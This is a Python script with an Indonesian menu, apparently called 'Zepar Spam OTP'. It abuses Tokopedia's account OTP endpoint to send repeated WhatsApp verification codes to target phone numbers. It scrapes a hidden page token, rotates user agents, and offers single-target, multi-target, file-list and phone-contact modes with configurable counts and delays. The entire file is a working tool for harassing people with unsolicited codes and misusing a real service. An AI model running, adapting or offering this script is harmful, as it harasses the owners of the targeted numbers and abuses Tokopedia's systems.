#!/usr/bin/python
import requests,random,json,time,sys,os,re

# -----------------------------------------------------------
# Nama Tool: ZEPAR SPAM OTP
# Creator: Zepar
# Feature: Tokopedia OTP Spam Only
# ---------------------------------------------------------------

# -----------------------WARNA----------------------------
p = '\x1b[0m'
m = '\x1b[91m'
h = '\x1b[92m'
k = '\x1b[93m'
b = '\x1b[94m'
u = '\x1b[95m'
bm = '\x1b[96m'
bgm = '\x1b[41m'
bgp = '\x1b[47m'
res = '\x1b[40m'
# -------------------------------------------------------

class ZeparSpam:
    def __init__(self, nomer):
        self.nomer = nomer
        
    def tokped_spam(self):
        rands = random.choice(open('ua.txt').readlines()).split('\n')[0]
        headers = {
            'User-Agent': rands,
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Origin': 'https://accounts.tokopedia.com',
            'Accept': 'application/json, text/javascript, */*; q=0.01',
            'X-Requested-With': 'XMLHttpRequest',
            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'
        }
        regist = requests.get('https://accounts.tokopedia.com/otp/c/page?otp_type=116&msisdn=' + self.nomer + '&ld=https%3A%2F%2Faccounts.tokopedia.com%2Fregister%3Ftype%3Dphone%26phone%3D{}%26status%3DeyJrIjp0cnVlLCJtIjp0cnVlLCJzIjpmYWxzZSwiYm90IjpmYWxzZSwiZ2MiOmZhbHNlfQ%253D%253D', headers=headers).text
        Token = re.search(r'\<input\ id=\"Token\"\ value=\"(.*?)\"\ type\=\"hidden\"\>', regist).group(1)
        data = {
            "otp_type": "116",
            "msisdn": self.nomer,
            "tk": Token,
            "email": '',
            "original_param": "",
            "user_id": "",
            "signature": "",
            "number_otp_digit": "6"
        }
        req = requests.post('https://accounts.tokopedia.com/otp/c/ajax/request-wa', headers=headers, data=data).text
        if 'Anda sudah melakukan 3 kali pengiriman kode' in req:
            return f'\x1b[91m[FAIL] Zepar Spam -> {self.nomer} \x1b[91mLimit 3x'
        else:
            return f'\x1b[92m[SUCCESS] Zepar Spam -> {self.nomer} {h}OTP Terkirim'

# ---------------------------Fungsi Utama---------------------------
def apakah():
    while True:
        lan = str(input(k + '\tIngin lanjut? y/n : ' + h))
        if lan.lower() == 'y':
            menu_utama()
        elif lan.lower() == 'n':
            print(p + '\n\tTerima kasih telah menggunakan Zepar Spam OTP')
            break
        else:
            continue

def single():
    nomer = str(input(k + '\tNomor target : ' + h))
    jm = int(input(k + '\tJumlah spam : ' + h))
    dly = int(input(k + '\tJeda (detik) : ' + h))
    print('\n')
    for oo in range(jm):
        z = ZeparSpam(nomer)
        print('\t' + z.tokped_spam())
        time.sleep(dly)
    apakah()

def multi():
    daftar_nomer = []
    jum = int(input(k + '\tJumlah nomor : ' + h))
    for i in range(jum):
        daftar_nomer.append(str(input(k + f'\tNomor ke-{i+1} : ' + h)))
    spm = int(input(k + '\tJumlah spam per nomor : ' + h))
    dly = int(input(k + '\tJeda (detik) : ' + h))
    print('\n')
    for i in range(spm):
        for nomor in daftar_nomer:
            z = ZeparSpam(nomor)
            print('\t' + z.tokped_spam())
        time.sleep(dly)
    apakah()

def dari_file():
    fil = str(input(k + '\tNama file : ' + h))
    if fil in os.listdir(os.getcwd()):
        nomor_list = open(fil, 'r').readlines()
        js = int(input(k + '\tJumlah spam per nomor : ' + h))
        dly = int(input(k + '\tJeda (detik) : ' + h))
        print('\n')
        for _ in range(js):
            for line in nomor_list:
                nomor = line.split('\n')[0]
                if nomor:
                    z = ZeparSpam(nomor)
                    print('\t' + z.tokped_spam())
            time.sleep(dly)
        apakah()
    else:
        print(m + f'\tFile {fil} tidak ditemukan')

def dari_kontak():
    os.system('termux-contact-list > .zepar_contact')
    kontak = json.loads(open('.zepar_contact', 'r').read())
    for idx, org in enumerate(kontak):
        print(m + str(idx+1) + ' ' + k + org['name'])
    pilih = int(input(u + '\tPilih nomor > ' + h)) - 1
    target = kontak[pilih]['number']
    dly = int(input(u + '\tJeda (detik) > ' + h))
    jumlah = int(input(u + '\tJumlah spam : ' + h))
    print('\n')
    for _ in range(jumlah):
        z = ZeparSpam(target)
        print('\t' + z.tokped_spam())
        time.sleep(dly)
    apakah()

def banner():
    os.system('clear')
    zepar_art = '''
\x1b[94m
╔═══════════════════════════════════════╗
║                                       ║
║   ███████╗███████╗██████╗  █████╗ ██████╗
║   ╚══███╔╝██╔════╝██╔══██╗██╔══██╗██╔══██╗
║     ███╔╝ █████╗  ██████╔╝███████║██████╔╝
║    ███╔╝  ██╔══╝  ██╔═══╝ ██╔══██║██╔══██╗
║    ███████╗███████╗██║     ██║  ██║██║  ██║
║    ╚══════╝╚══════╝╚═╝     ╚═╝  ╚═╝╚═╝  ╚═╝
║                                       ║
║         SPAM OTP - TOKOPEDIA          ║
║            Creator: Zepar             ║
╚═══════════════════════════════════════╝
\x1b[0m'''
    print(zepar_art)

def menu_utama():
    banner()
    print(b + '╔════════════════════════════════╗')
    print(b + '║' + h + '          ZEPAR SPAM OTP          ' + b + '║')
    print(b + '╠════════════════════════════════╣')
    print(b + '║' + m + '  [1] ' + bm + 'Single Target            ' + b + '║')
    print(b + '║' + m + '  [2] ' + bm + 'Multi Target             ' + b + '║')
    print(b + '║' + m + '  [3] ' + bm + 'Dari File                ' + b + '║')
    print(b + '║' + m + '  [4] ' + bm + 'Dari Kontak (Termux)     ' + b + '║')
    print(b + '║' + m + '  [0] ' + bm + 'Keluar                   ' + b + '║')
    print(b + '╚════════════════════════════════╝')
    
    pilih = str(input(b + '╚═► ' + u + 'Pilih' + m + ' : ' + h))
    
    if pilih == '1':
        single()
    elif pilih == '2':
        multi()
    elif pilih == '3':
        dari_file()
    elif pilih == '4':
        dari_kontak()
    elif pilih == '0':
        sys.exit()
    else:
        print(m + '             Pilihan salah')
        time.sleep(1)
        menu_utama()

if __name__ == '__main__':
    menu_utama()
